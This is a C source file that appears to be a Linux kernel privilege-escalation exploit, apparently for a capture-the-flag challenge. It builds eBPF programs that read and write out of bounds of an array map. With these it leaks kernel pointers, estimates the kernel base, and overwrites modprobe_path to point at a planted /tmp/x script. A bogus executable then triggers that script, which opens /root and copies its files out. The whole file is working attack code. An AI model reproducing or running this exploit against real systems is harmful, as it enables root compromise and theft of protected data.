#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/syscall.h>
#include <linux/bpf.h>

#define I(c,d,s,o,i) ((struct bpf_insn){.code=c,.dst_reg=d,.src_reg=s,.off=o,.imm=i})

int mfd;

int bpf_(int c, union bpf_attr *a, int s) { return syscall(__NR_bpf, c, a, s); }

int map_c() {
    union bpf_attr a = {.map_type = 2, .key_size = 4, .value_size = 0x100, .max_entries = 1};
    return bpf_(0, &a, sizeof(a));
}

int map_u(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(2, &a, sizeof(a));
}

int map_l(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(1, &a, sizeof(a));
}

int prog_l(struct bpf_insn *p, int n) {
    union bpf_attr a = {.prog_type = 1, .insns = (uint64_t)p, .insn_cnt = n, .license = (uint64_t)"GPL"};
    return bpf_(5, &a, sizeof(a));
}

int prog_r(int f) {
    char d[64] = {0};
    union bpf_attr a = {.test.prog_fd = f, .test.data_in = (uint64_t)d, .test.data_size_in = 64, .test.repeat = 1};
    return bpf_(10, &a, sizeof(a));
}

int oob_read_prog(int64_t off) {
    int n = 0;
    struct bpf_insn p[64];
    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j1 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j2 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0x7b, 0, 7, 8, 0);
    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);
    p[j1].off = end - j1 - 1;
    p[j2].off = end - j2 - 1;
    return prog_l(p, n);
}

int oob_write_prog(int64_t off, uint64_t val) {
    int n = 0;
    struct bpf_insn p[64];
    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j1 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);
    p[n++] = I(0xb7, 3, 0, 0, (int32_t)(val & 0xFFFFFFFF));
    p[n++] = I(0xb7, 4, 0, 0, (int32_t)((val >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 4, 0, 0, 32);
    p[n++] = I(0x4f, 3, 4, 0, 0);
    p[n++] = I(0x7b, 6, 3, 0, 0);
    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);
    p[j1].off = end - j1 - 1;
    return prog_l(p, n);
}

uint64_t arb_read(int64_t off) {
    uint32_t k = 0; uint64_t v[32] = {0}; v[0] = 63;
    map_u(&k, v);
    int fd = oob_read_prog(off);
    if (fd < 0) return 0;
    prog_r(fd); close(fd);
    map_l(&k, v);
    return v[1];
}

void arb_write(int64_t off, uint64_t val) {
    uint32_t k = 0; uint64_t v[32] = {0}; v[0] = 63;
    map_u(&k, v);
    int fd = oob_write_prog(off, val);
    if (fd < 0) return;
    prog_r(fd); close(fd);
}

int is_heap_ptr(uint64_t v) {
    if ((v >> 48) != 0xffff) return 0;
    uint64_t mid = (v >> 44) & 0xf;
    return (mid >= 0x8 && mid <= 0xb);
}

/* Check if pointer is in .rodata range (kbase + 0xc00000 to kbase + 0x1000000) */
int is_rodata_ptr(uint64_t v) {
    if ((v >> 32) != 0xffffffff) return 0;
    uint32_t lo = v & 0xffffffff;
    /* .rodata is at offset 0xc00000 from kbase */
    /* With KASLR, low 20 bits of offset into section are preserved */
    /* So we look for addresses where bits 23-20 are 0xc-0xf */
    uint8_t section = (lo >> 20) & 0xf;
    return (section >= 0xc && section <= 0xf);
}

/* modprobe_path offset from kbase */
#define MODPROBE_PATH_OFF 0x10be1e0
/* array_map_ops offset from kbase (in .rodata) */
#define ARRAY_MAP_OPS_OFF 0xc00260

int main() {
    setbuf(stdout, NULL);
    printf("=== PWN ===\n");

    mfd = map_c();
    if (mfd < 0) { perror("map"); return 1; }
    printf("[+] map: %d\n", mfd);

    /* Setup trigger */
    system("echo '#!/bin/sh' > /tmp/x");
    system("echo 'chmod 777 /root' >> /tmp/x");
    system("echo 'cat /root/* > /tmp/f' >> /tmp/x");
    system("echo 'chmod 777 /tmp/*' >> /tmp/x");
    system("chmod +x /tmp/x");
    system("echo -ne '\\xff\\xff\\xff\\xff' > /tmp/pwn");
    system("chmod +x /tmp/pwn");

    printf("[*] Scan\n");

    /* Find the ops pointer (should be in .rodata) and heap pointer */
    uint64_t ops = 0;
    int64_t ops_off = 0;
    uint64_t heap = 0;

    /* The ops pointer should be at the very beginning of bpf_map structure
     * which is at some negative offset from value[] */
    for (int64_t off = -0x400; off < 0; off += 8) {
        uint64_t v = arb_read(off);
        if (v == 0) continue;

        /* Look specifically for .rodata pointer (ops) */
        if (is_rodata_ptr(v) && ops == 0) {
            ops = v;
            ops_off = off;
            printf("[+] ops@%ld: 0x%lx\n", off, v);
        }

        if (is_heap_ptr(v) && heap == 0) {
            heap = v;
            printf("[+] heap@%ld: 0x%lx\n", off, v);
        }
    }

    if (!ops || !heap) {
        printf("[-] ops=%lx heap=%lx\n", ops, heap);
        /* Fallback: scan positive offsets for any kernel pointer */
        for (int64_t off = 0; off < 0x200; off += 8) {
            uint64_t v = arb_read(off);
            if ((v >> 32) == 0xffffffff && ops == 0) {
                ops = v;
                printf("[+] kptr@%ld: 0x%lx\n", off, v);
            }
            if (is_heap_ptr(v) && heap == 0) {
                heap = v;
                printf("[+] heap@%ld: 0x%lx\n", off, v);
            }
        }
    }

    if (!ops) {
        printf("[-] No kernel pointer\n");
        return 1;
    }
    if (!heap) {
        printf("[-] No heap, using estimate\n");
        heap = ops - 0x70000000000000ULL;  /* Rough estimate */
    }

    /* Calculate kernel base from ops pointer */
    /* ops should point to array_map_ops at kbase + ARRAY_MAP_OPS_OFF */
    /* But the exact offset may vary, so align to 2MB and try offsets */
    uint64_t kbase_guess = (ops - ARRAY_MAP_OPS_OFF) & ~0x1fffffULL;
    uint64_t our_loc = heap & ~0xfffULL;

    printf("[*] ops: 0x%lx\n", ops);
    printf("[*] kbase~: 0x%lx\n", kbase_guess);
    printf("[*] our: 0x%lx\n", our_loc);

    /* Try different 2MB offsets to find modprobe_path */
    printf("[*] Search\n");
    int found = 0;

    for (int delta = -8; delta <= 8 && !found; delta++) {
        uint64_t kbase = kbase_guess + delta * 0x200000;
        uint64_t mp_addr = kbase + MODPROBE_PATH_OFF;
        int64_t mp_off = (int64_t)(mp_addr - our_loc);

        uint64_t cur = arb_read(mp_off);
        char *c = (char*)&cur;

        /* Check for /sbin or /usr path */
        if (c[0] == '/' && ((c[1] == 's' && c[2] == 'b') ||
                            (c[1] == 'u' && c[2] == 's'))) {
            printf("[+] Found @d=%d: \"%.8s\"\n", delta, c);

            arb_write(mp_off, 0x0000782f706d742fULL); /* /tmp/x */

            printf("[*] Trigger\n");
            system("/tmp/pwn 2>/dev/null");
            sleep(1);

            printf("[*] Flag:\n");
            system("cat /tmp/f 2>/dev/null");
            system("cat /root/* 2>/dev/null");
            found = 1;
        }
    }

    if (!found) {
        printf("[-] modprobe not found\n");
    }

    printf("\n[*] Done\n");
    system("cat /tmp/f 2>/dev/null || echo 'Nope'");
    close(mfd);
    return 0;
}
